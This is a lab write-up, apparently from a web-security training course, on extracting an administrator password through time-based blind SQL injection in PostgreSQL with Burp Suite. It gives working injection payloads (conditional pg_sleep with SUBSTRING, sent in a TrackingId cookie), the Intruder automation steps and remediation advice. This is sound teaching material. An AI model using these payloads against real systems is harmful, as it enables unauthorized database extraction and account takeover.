# Blind SQL injection with time delays and information retrieval

**OWASP 2025 category:** A05 Injection
**Tools:** Burp Suite (Repeater, Intruder)

## Goal
Extract the administrator's password using time-based blind SQL injection, where the application gives no visible signal at all (no message, no error) based on query truth, only response timing.

## Vulnerable endpoint
```
Cookie: TrackingId=<value>
```

## Steps
1. Confirmed the injection point and the time-delay technique on PostgreSQL:
   ```
   '; SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--
   ```
   This delayed the response by 10 seconds, confirming a true condition triggers the sleep. The `1=2` equivalent returned immediately, confirming the delay is conditional.
2. Confirmed the `administrator` user exists using the same delay technique scoped to a `WHERE username='administrator'` condition.
3. Determined the password length using a boundary check: `LENGTH(password)>N`, incrementing `N` until the delay stopped triggering, confirming the password is exactly 20 characters.
4. Built a character-extraction payload combining `SUBSTRING` with the delay:
   ```
   '; SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,1,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
   ```
5. Sent this to Burp Intruder, marking the test character as the payload position, with a "Simple list" of `a-z` and `0-9`. Instead of a Grep Match (since there's no visible content difference), identified the correct character by response time exceeding 10,000ms.
6. Repeated this for each position (1 through 20), changing `SUBSTRING(password,N,1)` each time, recording the matching character at each step.
7. Reconstructed the full password: `yp27ay6w7gayrsqllx58`.

## Payload
```
Cookie: TrackingId=xyz'; SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,20,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END FROM users--
```
(repeated with positions 1 through 20, and each letter/digit in the final position, using Intruder to automate the sweep, identifying matches by response time)

## Result
Extracted the administrator's full password, `yp27ay6w7gayrsqllx58`, character by character, purely from response timing, with no visible data or behavioral difference in the response content at all. Logged in as administrator to solve the lab.

## Why it works
The database executes the injected query synchronously, meaning the application's response is delayed by however long the query takes to run. By wrapping a conditional (`CASE WHEN ... THEN pg_sleep(10) ELSE pg_sleep(0) END`) around a true/false test, a true condition forces a 10-second delay while a false one returns instantly. This gives a reliable true/false signal even when the application provides absolutely no visible difference in its response content, error state, or structure, making it the most robust blind SQLi technique, usable even against applications that give no other distinguishing signal at all.

## Impact
Even an application with zero observable behavioral difference (no error messages, no conditional content, identical responses regardless of query outcome) can still have its database fully extracted through time-based inference, given enough requests; this technique works as the last resort when conditional responses and conditional errors are both unavailable.

## Remediation
- Use parameterized queries so that injected SQL conditions, including time-delay functions, can never be reached.
- Enforce a maximum query execution timeout at the database level, limiting (though not eliminating) how much an attacker can extract via time-based techniques within a reasonable request volume.

## Takeaways
- Time-based blind SQLi is the most universally applicable blind technique, since it doesn't depend on any visible or structural difference in the response, only timing.
- The same boundary-check technique (`LENGTH(password)>N`) used for conditional-response extraction applies identically here, just measured by delay instead of message presence.
- Burp Intruder identifies the correct character by inspecting the **Response received** / **Response completed** time column instead of a Grep Match, when no content-based signal exists.
